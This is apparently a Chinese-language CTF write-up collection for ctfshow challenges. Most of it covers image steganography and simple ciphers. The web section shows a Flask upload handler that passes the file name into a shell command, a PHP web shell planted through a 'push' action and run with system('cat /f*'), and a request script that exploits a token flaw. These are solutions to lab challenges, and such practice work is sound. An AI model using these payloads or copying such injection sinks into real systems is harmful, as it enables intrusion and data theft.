# Time       ：2022/10/20 15:16
# Author     ：g4_simon
# version    ：python 3.9.7
# Description：TSTEG-WEB
# flag is in /app/flag.py
"""
from flask import *
import os
#初始化全局变量
app = Flask(__name__)
@app.route('/', methods=['GET'])
def index():
    return render_template('upload.html')
@app.route('/upload', methods=['GET', 'POST'])
def upload_file():
    if request.method == 'POST':
        try:
            f = request.files['file']
            f.save('upload/'+f.filename)
            cmd="python3 tsteg.py upload/"+f.filename
            result=os.popen(cmd).read()
            data={"code":0,"cmd":cmd,"result":result,"message":"file uploaded!"}
            return jsonify(data)
        except:
            data={"code":1,"message":"file upload error!"}
            return jsonify(data)
    else:
        return render_template('upload.html')
@app.route('/source', methods=['GET'])
def show_source():
    return render_template('source.html')
if __name__ == '__main__':
    app.run(host='0.0.0.0',port=80,debug=False)
```

![](./images/144.webp)

![](./images/145.webp)

## Is_Not_Obfuscate

![](./images/146.webp)

![](./images/147.webp)

```
eJwNkze2o0AABA9EAAI0gmADGGEGEE74DI/w3p1+/wX69euqzpVDJ2a/GkWO4z4QQpnTUq9P5fFd3Uu+YvM2ht+ZXSvYiLXq0o8zaUZ/KSKHeeauPge1HS1rQOaCRvmX5oevKRQajpkc1lMgFhD9uJCH4CSDtZnx8zALzJLhLR2K+WAbhIjf62yY9EFNAfOklJvHScguku8Y5yhtuZSeNGY1vr+NHn6Jn3MYCnm/z9GbI9TH0XZfPPoqqZRrKo48Gdz+odPf29M09uAXmYMftuX5lbIg586dsj8IPGvx3sRUZROiNLXSiM4s1dil6jpvB8cst8uk6ftkZcIF9tF4N0l7mIhew6On6LVPiWk7YaFYcBSI+CLjlUx0heeixgqiWcRtNyHMfs64sx7oVEPY4ZVZg/EmgnR+x6othXTZ2ZGQsEYvRa/U1LaK/4D7Op3ZKrKFnzAs01qSCbbf+P097nH5uUElYiGbytryRvxAe4t1V5PA2dkKlweEANhJ+DU5vzz0+doHA+3opUlU80ol9Ghxas7B3bayW892QCULlB3LuNEEaS2mp1LoXm8dTJAZgM3BGfCHNYbkODF0DqNXrFCMswdFjb9cCnMokKdNZnLUubhW0yA4h807ywaHFZvPxCuG05XdxV6nLiZapgdgHjFpXFbnrwz9LIzLCGMw+F7BHMJPheaGD3faUo71nCiV6QWQu0VW/O2DvG+eubaq5t1a5Y3tYJmti6soht26kuF7jUUg+vZz3guJPIhqEvujvCubvp9WFznqRBETu6RM8yssRUdkXOcelo3bvnM3onXcf9+kQvcSUbuwuEnWHYzn16/ewTo+gVIqv0+DNJC0YUGs9kWnS2+1sAvpdp6qe46VGHNv5Ehm8XNg9SPQyrFYwqRuQZZ/r2muD0WE4G5qRRQ8dnmkgxTVF7Zh61/yvmis14AVf3UwjoHywgVs7MNevg/tCL4JwsgHx6FLo0CANOoThXQcpMmu1ZcY+MB7L5c4S+5arvpFKn/GN4KvCEWYZ+r7inzI+ng3O1T0eaaqFmy63HfCz4xYWYn4PFjC7ukhBJfY7E+fPm6bO7/jSe+2SuGuZ5Crxj8yPiLLA1h61snzuxvqfM0ulqNmp/SzwQLyo5N5HVZEVzMdqY7RiEqT6/FOLji7N/7E3c+8ZLOGGQcDJMM5FARuDOfYyh09+M+I1Hdc+bCze4S0TuOa3j7orHPzP/BLQQLKt6c4cLZ42QbgJwmpowDmVjo/R6dyCuJbWwKGS8BVtzxfh2YhYu+r1n7mrY7nPTxszI6w/TWAErJEBVZwXlj33RDqfi+u45uVP292vZOCDP0RHKuVL20QeMwhqsY47fQ7ZuLeKP/9+w8pT7oT
```

![](./images/148.webp)

改完前端点执行就能解密了

![](./images/149.webp)

```
Anything is good?Please test it. <?php
header("Content-Type:text/html;charset=utf-8");
include 'lib.php';
if(!is_dir('./plugins/')){
    @mkdir('./plugins/', 0777);
}
//Test it and delete it ！！！
//测试执行加密后的插件代码
if($_GET['action'] === 'test') {
    echo 'Anything is good?Please test it.';
    @eval(decode($_GET['input']));
}

ini_set('open_basedir', './plugins/');
if(!empty($_GET['action'])){
    switch ($_GET['action']){
        case 'pull':
            $output = @eval(decode(file_get_contents('./plugins/'.$_GET['input'])));
            echo "pull success";
            break;
        case 'push':
            $input = file_put_contents('./plugins/'.md5($_GET['output'].'youyou'), encode($_GET['output']));
            echo "push success";
            break;
        default:
            die('hacker!');
    }
}

?>
```

利用好push和pull即可，先用push传马，再用pull执行它

```
?action=push&output=<?php eval($_GET[1]);?>
```

```
?action=pull&input=d6e1f0ec8980b49f6061227495a77a44&1=system("cat /f*");
#d6e1f0ec8980b49f6061227495a77a44 为 <?php eval($_GET[1]);?> youyou的md5值；
```

![](./images/150.webp)

## 龙珠NFT

没太懂，[参考](https://www.xl-bit.cn/1042.html)

```
import requests
import json
import base64
import random
url='http://18a60993-f1a3-4ba2-87e2-05d8deae3763.challenge.ctf.show/'

s=requests.session()
username=str(random.randint(1,100000))
print(username)
r=s.get(url+'?username='+username)
responses=[]

for i in range(10):
        r=s.get(url+'find_dragonball')
        responses.append(json.loads(r.text))

for item in responses:
        data=json.dumps({'player_id':item['player_id'],'dragonball':item['dragonball'],'round_no':item['round_no'],'time':item['time']})
        miwen=base64.b64decode(item['address'])
        round_no=item['round_no']
        if round_no in [str(i) for i in range(1,8)]:
                fake_address=miwen[:64]+miwen[80:]
                fake_address=base64.b64encode(fake_address).decode()
                r=s.get(url+'get_dragonball',params={"address":fake_address})

r=s.get(url+'flag')
print(r.text)
```

## 无一幸免_FIXED

```
<?php
include "flag.php";
highlight_file(__FILE__);

if (isset($_GET['0'])){
    $arr[$_GET['0']]=1;
    if ($arr[]=1){
        die("nonono!");
    }
    else{
        die($flag);
    }
}
?>
```

revenage版本。$arr[]=1意思是在数组中追加一个数并且赋值为1，比如数组种只有0，1，2，他就会赋值让$arr[3]=1，所以永真了，所以我们得让它失效。考点是索引数组最大下标等于最大int数，对其追加会导致整型数溢出，进而引起追加失败，32位最大是231-1，64位是263-1，也就是2147483647与9223372036854775807，所以输入?0=9223372036854775807即可

# MISC

## 图片篇(基础操作)

## misc1

图片里就是flag，识别一下文字就行了

## misc2

附件是一个txt，内容一看就知道其实是个png，改后缀成png然后就是flag了

## misc3

bpg图片，正常不能打开，下载个可以读的软件：https://bellard.org/bpg/

```
bpgview.exe misc3.bpg
```

## misc4

附件六个文本还有一个没后缀。

一眼png，改后缀为png

![](./images/151.webp)

一眼jpg

![](./images/152.webp)

一眼bmp

![](./images/153.webp)

一眼gif

![](./images/154.webp)

tif图片，没见过

![](./images/155.webp)

riff，没见过

![](./images/156.webp)

最后一个misc4里是一个词频分析，不过出来的flag没啥用，正确的flag就是把前六个图片后缀改了拼在一起

## 图片篇(信息附加)

## misc5

附在文件尾

## misc6

ctrl f就搜到了

## misc7

ctrl f就搜到了

## misc8

foremost分离图片

## misc9

ctrl f

## misc10

binwalk -e 然后第一个文件就是flag

## misc11

多个IDAT数据导致显示不出来flag，删除其他IDAT数据，只保留flag的即可得到flag。
具体做法就是把第一个IDAT块的png数据删除，然后另存为一张新图片

![](./images/157.webp)

## misc12

用pngdebugger misc12.png没跑出来有IDAT数据crc错误，经测试需要删掉前8个IDAT块

## misc13

> 13是这样的，文件里一共塞了四个flag，需要判断哪一个是正确的。根据题目提示，“flag位置”在文件末尾，找到文件末尾的IEND块，会发现这个块是14字节而非通常的12字节，也就是说这个块除了4位长度、4位标识和4位CRC，还带了两位数据（通常IEND块是不带数据的，但它也可以带，这应该就是本题知识点）。这两位数据就是正确flag开头那个c字符的字节序号。换句话说其实先找到IEND块里这个序号，然后去找对应的字节，一眼就能看到flag了。强行硬找的话一般会找到第一个，那个是假的；

```
a="631A74B96685738668AA6F4B77B07B216114655336A5655433346578612534DD38EF66AB35103195381F628237BA6545347C3254647E373A64E465F136FA66F5341E3107321D665438F1333239E9616C7D"

flag=""
for i in range(0,len(a),4):
    hexStr=a[i:i+2]
    flag+=chr(int("0x"+hexStr,16))
print(flag)
```

所以一句话，就是找最后一个区块数据里的flag，隔一个提取即可

![](./images/158.webp)

## misc14

直接binwalk -e分离不出来，但是看执行结果可以知道就是从2103位开始隐藏了个图片，所以直接用dd命令从2103位开始提取即可：

```
dd if=misc14.jpg of=flag.jpg skip=2103 bs=1
```

![](./images/159.webp)

## misc15

ctrl f

## misc16

binwalk -e即可

## misc17

zsteg发现有额外数据，使用zsteg -E “extradata:0” misc17.png > flag.txt把额外数据提取出来

![](./images/160.webp)

然后binwalk -e flag.txt即可

## misc18

exiftool misc18.jpg

## misc19

exiftool misc19.tif

## misc20

exiftool misc20.jpg

## misc21

exiftool misc21.jpg

![](./images/161.webp)

把这四段数字转十六进制拼在一起包上ctfshow{}就是flag了

## misc22

缩略图隐写

```
exiftool -ThumbnailImage -b misc22.jpg > 1.jpg
```

ctfshow{dbf7d3f84b0125e833dfd3c80820a129}

## misc23

![](./images/162.webp)

Timestamp指的是时间戳，DECtoHEX是十进制转十六进制，所以就是把History When : 1997:09:22 02:17:02+08:00, 2055:07:15 12:14:48+08:00, 2038:05:05 16:50:45+08:00, 1984:08:03 18:41:46+08:00转成时间戳再转成16进制

## misc41

题目描述是**H4ppy Apr1l F001’s D4y！**010打开全局搜索F0 01，可以发现高亮组成了flag(真有想象力的一道题)

![](./images/163.webp)

ctfshow{fcbd427caf4a52f1147ab44346cd1cdd} 有几个说实话一直没看清

## 图片篇(文件结构)

## misc24

要改宽高了，PuzzleSolver!启动！

![](./images/164.webp)

## misc25

同上

## misc26

同上

## misc27

jpg没法爆破了，自己改大点吧，运行jpg模板，把Y那里改大点

![](./images/165.webp)

## misc28

![](./images/166.webp)

下面还有一个ushort ImageHeight，没截完，反正把height都改大了就行了

## misc29

![](./images/167.webp)

把每一帧都拉大，在第八帧就看到flag了

## misc30

PuzzleSolver!启动！

## misc31

继续启动！

## misc32

还得启动！

## misc33

仍然启动！

## misc34

再次启动！

## misc35

先把高度改成600，可以看到flag了，然后写脚本遍历宽度

![](./images/168.webp)

```
import struct
filename = "misc35.jpg"
with open(filename, 'rb') as f:
    data = f.read()
    for i in range(901,1000):
        name = str(i) + ".jpg"
        f1 = open(name,"wb")
        new = data[:159]+struct.pack('>h',i)+data[161:]
        f1.write(new)
        f1.close()
```

998看到flag

![](./images/169.webp)

## misc36

高度改成300可以看到flag的影子，然后继续爆破宽度即可

![](./images/170.webp)

```
import os
import binascii
import struct
bp = open("misc36.gif", "rb").read()
#for i in range(901,1500):
for i in range(920,951):
    #根据题目给的图片格式修改后缀
    image_name=''+str(i)+'.jpg'
    image=open(image_name,"wb")
    #png
    #data=bp[:16] + struct.pack('>i', i)+bp[20:24]+bp[24:]#png
    #jpg
    #data=bp[:157]+bp[157:159] + struct.pack('>h', i)+bp[161:]  #jpg
    #gif
    data=bp[:38]+ struct.pack('>h', i)[::-1]+bp[40:42] +bp[42:]#gif
    image.write(data)
    image.close()
```

## misc37

有些帧里藏了flag，一个一个找即可

## misc38

apng隐写，其实就是png形式的gif罢了，honeyview看即可

## misc39

不同帧之间的时间间隔进行隐写

```
identify -format "%T " misc39.gif > 1.txt
```

得到的一串36和37，考虑把37换成1、36换成0，每7位转一个字符

```
s="11000111110100110011011100111101000110111111101111111011011010101100100111000011000101100101100110110011001110010111001011010111001101100010011011111000101100101011001001101100111000110010001110010110110011001111000010111001110010111000101100011110000101100000110100011010101110011111101"
flag=""
for i in range(41): #287//7
    flag += chr(int(s[7*i:7*(i+1)],2))
print(flag)
```

## misc40

用APNG Disassembler分离apng，可以看到不但分离出来了图片还分离出来了txt文本

![](./images/171.webp)

1000前面那个102一眼ascii码，写一个脚本提取一下即可

```
flag=""
for i in range(28,69): #flag内容从28位开始
    f = open('apngframe'+str(i)+'.txt')
    s = f.read()
    flag += chr(int(s.split("/")[0][6:]))
print(flag)
```

## misc42

![](./images/172.webp)

99 116往后刚好是ctfshow啥啥啥的ascii码，所以ascii转一下chr即可

```
a="99,116,102,115,104,111,119,123,48,55,56,99,98,100,48,102,57,99,56,100,51,102,50,49,53,56,101,55,48,53,50,57,102,56,57,49,51,99,54,53,125"
c=a.split(',')
flag=""
for i in range(0,len(c)):
    flag+=chr(int(c[i]))
    print(flag)
print(flag)
#ctfshow{078cbd0f9c8d3f2158e70529f8913c65}
```

## misc43

```
PNGDebugger.exe C:\Users\user\Downloads\misc43\misc43.png >1.txt
```

因为题目描述中说错误中藏着答案，我们把crc-code=xxx检验crc失败的那些值都提取出来然后转str即可

```
import binascii

hex_str = "93A62E63746673686F777B36656232353839666666663565333930666536623837353034646263303839327D"
byte_data = binascii.unhexlify(hex_str)
str_data = byte_data.decode('utf-8', errors='ignore')

print(str_data)
```

## misc44

将文本前10行和最后4行没用的删掉(因为第一个和最后一个不是我们要的IDAT数据块，第一个是一个IHDR，最后一个数据为空，没有意义)。然后写脚本，把CRC OK的替换成1，CRC FAILED替换成0

```
f=open("1.txt","r")
s=f.read()
f.close()
flag=""
for i in s.split():
    if "OK!" == i:
        flag += "1"
    elif "FAILED" ==i:
        flag += "0"
print(flag)
#11111111111111110110001101110100011001100111001101101000011011110111011101111011011000110110001100110001011000010110011000110011001100100110001001100110001110010011011000110011001100000011100001100110011000110011000100110010001101100011001100110010001100110011000101100010011001010011011100111000001100110110011000110110001110010110010101111101
print(len(flag)) #344
for i in range(43):
    print(chr(int(flag[8*i:8*(i+1)],2)),end="")
```

## misc45

<https://cdkm.com/cn/png-to-bmp>把png转bmp，然后binwalk -e就能分离出flag

## misc46

```
identify misc46.gif > message.txt
```

提取出来的0+0、174+49、196+47这些是偏移量，我们视作坐标，写脚本画图

```
from PIL import Image
import matplotlib.pyplot as plt
f = open('message.txt')
pp = []
while 1:
    c = f.readline()
    if c:
        s = eval(c.split('+')[1]+','+c.split('+')[2][:2])
        pp.append(s)
        print(s)
        # print(c)
    else:
        break
img = Image.new('RGB',(400,70),(255,255,255))
for i in pp:
    new = Image.new('RGB',(1,1),(0,0,0))
    img.paste(new,i)
plt.imshow(img)
plt.show()
```

## misc47

给了一个apng，apng格式每一个IDAT块前面都会有一个fcTL块，其中包含水平垂直偏移量，和上题一样画图即可

```
import struct
from PIL import Image
import matplotlib.pyplot as plt
f = open('misc47.png','rb')
c = f.read()
c = c[c.index(bytes.fromhex('6663544C00000001')):]
pp = []
for i in range(1,1124,2):
    start = c.index(bytes.fromhex('6663544C0000')+struct.pack('>h',i))
    # start = c.index(bytes.fromhex('6663544C000000'+hex(i)[2:]))
    # print(start)
    fc = c[start:start+30]
    print(fc[18:20],fc[22:24])
    print(struct.unpack('>h',fc[18:20])+struct.unpack('>h',fc[22:24]))
    pp.append(struct.unpack('>h',fc[18:20])+struct.unpack('>h',fc[22:24]))
    # print(fc.index(b'\xb6'),fc.index(b'\x34'))
# print(c[:100])
img = Image.new('RGB',(400,70),(255,255,255))
for i in pp:
    new = Image.new('RGB',(1,1),(0,0,0))
    img.paste(new,i)
plt.imshow(img)
plt.show()
```

## misc48

![](./images/173.png)

统计FF的数量再减一，ctfshow{}中包含32个字符。

> > 0 12 11 0 7 10 13 13 9 0 9 13 0 13 6 0 10 9 2 1 0 1 10 8 11 5 12 7 2 2 3 10
> >
> > 转为16进制得到，ctfshow{0cb07add909d0d60a92101a8b5c7223a}

## misc49

把FFE后面的那个字符提取出来，再连接在一起，一共32位()，这就是flag

ctfshow{0c618671a153f5da3948fdb2a2238e44}

## 图片篇(颜色通道)

## misc50

![](./images/174.webp)

## misc51

![](./images/175.webp)

除了前几个其他颜色频率都是0.0015，其中第三个和第二个，看起来有问题一点，我们新建一个黑色背景图片，如果坐标(x,y)对应的颜色为上述两种其一就把它变成白色

```
from PIL import Image
im=Image.open('51.png')
im = im.convert('RGB')
img = Image.new("RGB",(900,150))

for h in range(900):
    for w in range(150):
        s = im.getpixel((h,w))
        if s == (64, 96, 128) or s == (128, 96, 64):
            img.putpixel([h, w], (255, 255, 255))
img.show()
```

![](./images/176.webp)

## misc52

这次取出现次数最少的十种

```
from PIL import Image
im=Image.open('misc52.png')
im = im.convert('RGB')
img = Image.new("RGB",(900,150))
lt = [(130, 176, 116),(72, 217, 123),(146, 16, 141),(130, 241, 105),(251, 160, 136),(5, 129, 88),(167, 46, 187),(20, 65, 141),(96, 231, 225),(196, 144, 18)]
for h in range(900):
    for w in range(150):
        s = im.getpixel((h,w))
        if s in lt:
            img.putpixel([h, w], (255, 255, 255))
img.show()
```

ctfshow{f87ad503c2c1*6347*1f*be768c9d7a9d6c}*

## misc53

![](./images/177.webp)

## misc54

![](./images/178.webp)

![](./images/179.webp)

![](./images/180.webp)

这三个通道零位有隐写

![](./images/181.webp)

## misc55

先把图片翻转过来

```
from PIL import Image

img = Image.open('misc55.png')

img.transpose(Image.FLIP_TOP_BOTTOM).save('out.png')
```

![](./images/182.webp)

隐藏了一个压缩包

![](./images/183.webp)

save bin出来解压就是flag了

## misc56

R4、R2、R1、G4、G2、G1通道均有隐写痕迹，选这几个即可

![](./images/184.png)

## 原谅杯

### 来份色图

不想写wp了捏/(ㄒoㄒ)/~~

对setu进行如下操作然后保存为1.bin，然后改后缀名变为1.png

![](./images/185.webp)

对setu用foremost分出一张图片，同上操作，最后对两张图片盲水印即可

## 七夕杯

### 杂项签到

010editor打开图片拖到最后就找到flag了

```
ctfshow{misc_sign_is_easy}
```

### 你会lsb吗

把附件拖进010editor，会发现它里面一堆KP，一看就是zip的PK倒序了，写一个脚本置换一下

```
f = open('zip', 'rb').read()
res = open('1.zip', 'wb')
res.write(f[::-1])
```

把1.zip解压一下得到一张图片

![](./images/186.webp)

有一个ctfshow，可能是什么密码，lsb，再加上给了密码，可以联想到用cloacked-pixel对图片进行解码

```
python2 lsb.py extract stego.png 1.txt ctfshow
```

呵呵，这个工具得在python2用，安装库都安了一个小时，推荐一个文章：[Kali Python2.7安装pip2和模块方法](https://blog.csdn.net/huayimy/article/details/128338899)

解出来一个文本，里面是emoji-aes加密的，用https://aghorler.github.io/emoji-aes/解密即可，密码还是ctfshow，rotation选2

![](./images/187.webp)

```
ctfshow{D0u_Y0u_7now_em0js-AES}
```

总结下emoji的考点：emoji编码([base100](https://ctf.bugku.com/tool/base100))，[emoji-aes](https://aghorler.github.io/emoji-aes/#)，[emoji2text](https://txtmoji.com/)，其中后两个需要密码，还有个Cloakify，可以用Cloakify-Powershell把emoji转为文件。

# 菜狗杯

## 杂项签到

用010editor打开三哈的图片，直接搜索ctfshow就拿到flag了

## 损坏的压缩包

foremost分离出图片

![](./images/188.webp)

## 谜之栅栏

![](./images/189.webp)

cfhwfaab2cb4af5a5820}

tso{06071f997b5bdd1a

两个拼起来就是flag了

`ctfshow{f0a6a0b721cfb949a7fb55ab5d8d210a}`

## 你会数数吗

一眼词频分析

![](./images/190.webp)

ctfshow{a1b2d3e4g56i7j8k9l0}

## 你会异或吗

![](./images/191.webp)

![](./images/192.webp)

异或后得到图，图上有flag

## flag一分为二

用foremost分离后，图片在Linux中打不开，说是CRC的问题，那显然就得改高度了,

运行模板，改高度(之前重庆大学生那个题有过教程，感觉他们题差不多)

![](./images/193.webp)

然后就看得到一部分flag，但还有一部分：

![](./images/194.webp)

已知改图片没有附件，所以另一部分flag肯定也在这张图里，在哪儿呢？直接联想到盲水印了，重邮办比赛的题不会偷的这个比赛吧😓

![](./images/195.webp)

所以flag就是：ctfshow{FirstP@RTSecondP@rTMikumiku~}

## You and me

下载附件得到两张图片，一看就是盲水印了，之前也复现也提到过了，难绷，重庆大学生竞赛之前遇到了就好了

![](./images/196.webp)

## 黑丝白丝还有什么丝？

黑丝为 1 白丝为 0 转场动画为分割标志，然后题目提示了是莫斯密码嘛：

```
011 00001 10 1 1 11111 1000 000 11 11 111 010 0 1010 001 1 0
```

解一下就行了：ctfshow{W4NTT0B3MORECUTE}

## 我吐了你随意

[零宽度隐写](http://330k.github.io/misc_tools/unicode_steganography.html)

![](./images/197.webp)

ctfshow{OP_is_for_Over_Power}

## 这是个什么文件？

![](./images/198.webp)

看来是伪加密

改了之后解压出来一个神秘文件

![](./images/199.png)

一眼pyc，改后缀，找个[在线平台](https://tool.lu/pyc/)反编译一下：

```
#!/usr/bin/env python # visit https://tool.lu/pyc/ for more information # Version: Python 3.7 flag = bytes([     99,     116,     102,     115,     104,     111,     119,     123,     99,     100,     106,     110,     106,     100,     95,     53,     54,     53,     102,     95,     71,     67,     68,     72,     95,     107,     99,     114,     105,     109,     125]).decode() print(flag)
```

ctfshow{cdjnjd_565f_GCDH_kcrim}

## 抽象画

![](./images/200.webp)

base一把梭出来一眼16进制，可能可以组成图片

![](./images/201.webp)

![](./images/202.webp)

保存完得到一个奇怪的图片

![](./images/203.webp)

用[npiet](https://www.bertnase.de/npiet/)可以得到flag（没见过）

先点击npiet-start.bat启动cmd，然后npiet.exe 图片名即可

![](./images/204.webp)

## 迅疾响应

[链接](https://merricx.github.io/qrazybox/)

![](./images/205.png)

![](./images/206.webp)

![](./images/207.webp)

![](./images/208.webp)

![](./images/209.webp)

## 我可没有骗你

先爆破密码：55813329，得到的mp3文件改wav后缀，然后用silent eye即可

![](./images/210.webp)

## 你被骗了

解压出来得到一个mp3文件，属性里看到flag，但那个是假的，考虑MP3Stego

```
Decode.exe -X cipher.mp3 -P
```

![](./images/211.webp)

![](./images/212.webp)

## 一闪一闪亮晶晶

压缩包里图片可以直接解压出来，是汉信码

![](./images/213.webp)

[在线识别](https://tuzim.net/hxdecode/)得到压缩包密码：CDBHSBHSxskv6

![](./images/214.webp)

得到的音频是sstv

参考[Misc SSTV慢扫描电视&无线电方法](http://t.zoukankan.com/LEOGG321-p-13731156.html)

![](./images/215.webp)

ctfshow{NNICCETOMMETYOU}

## 一层一层一层地剥开我的♥

压缩包解压出来的文件如下

![](./images/216.webp)

通过经验可以判断，这个压缩包其实不是压缩包，而是一个docx文件，改后缀名，打开后得到一些奇怪的字符，字体名为Wingdings 3

![](./images/217.webp)

改字体得到正常文字

![](./images/218.webp)

没得到什么有效信息，binwalk得到两个压缩包

![](./images/219.webp)

0.zip是那个docx文件，而那个2983.rar有压缩包密码，密码是Twinkle twinkle little star,how I wonder what you are的简谱：**11556654433221**（这谁想的到），得到一个文件一张图

![](./images/220.webp)

FFD9（jpg文件尾）后面又跟着FFD8FF（jpg文件头）

![](./images/221.webp)

把FFD8FF之后的十六进制数据复制下来然后新建后可获得一个jpg图片文件，具体参考前面抽象画的wp

![](./images/222.webp)

打开那个♥按我下面的步骤改成rar文件

![](./images/223.webp)

![](./images/224.webp)

多了四组00，修改成rar文件头52617221即可，修改完毕后保存并加上rar后缀

![](./images/225.webp)

压缩包的密码是图片上的winkwink~

![](./images/226.webp)

最后这个emoji是[base100](https://ctf.bugku.com/tool/base100)

![](./images/227.webp)

ctfshow{Wa0_wa_Congr@tulations~}

这次比赛学了不少emoji相关的加密，比如[emoji-aes](https://aghorler.github.io/emoji-aes/#)、[emoji2text](https://txtmoji.com/)、[base100](https://ctf.bugku.com/tool/base100)（emoji编码），其中emoji-aes和emoji2text需要密码

## 打不开的图片

求反即可

![](./images/228.webp)

![](./images/229.webp)

# CRYPTO

## 密码签到

![](./images/230.webp)

base一把梭：ctfshow{welcome_2_caigou_cup}

## Caesar

显然是凯撒，随便试试就出来了

![](./images/231.webp)

ctfshow{Welcome to CTFshow vegetable dog cup!}

## 0x36d

长见识了，原来emoji密码还有这种[txtmoji](https://txtmoji.com/)，我之前只知道emoji编码和aes-emoji

这里的密码就是0x36d的十进制，也就是877

![](./images/232.webp)

## 类型-7

没听过，现在想来题目就是提示了——[type 7加密](https://www.bejson.com/encrypt/type7_decode/)：

![](./images/233.webp)

## @bash

[埃特巴什码](http://www.hiencode.com/atbash.html)，又是谐音梗，绷不住了

ctfshow{LOVEMUMUZI}

## This is Sparta

密文是：

```
WFlni~seseds~lh ~@codyc~_owoot~Bm guf~oev rsTy ec ha!tgufon!oeplwj? t!a{i!Ca gy@Tba oi}
```

[斯巴达手杖加密](http://www.atoolbox.net/Tool.php?Id=915)，被我百度到了，但我用这个网站没做出来，看了其他人的wp，发现要用这个[栅栏密码的网站](http://mmoersima.00cha.net/shanlan.asp)，但是还是没做出来，看了答案后知道，答案为：

```
Welcome to CTFshow vegetable dog cup! and your flag is ctfshow{yo~~~~~~Tanji_is_@_Boy!!?!@}
```

用位移为7确实能整出明文来，但没法从明文还原到明文，难绷：

![](./images/234.webp)

![](./images/235.webp)
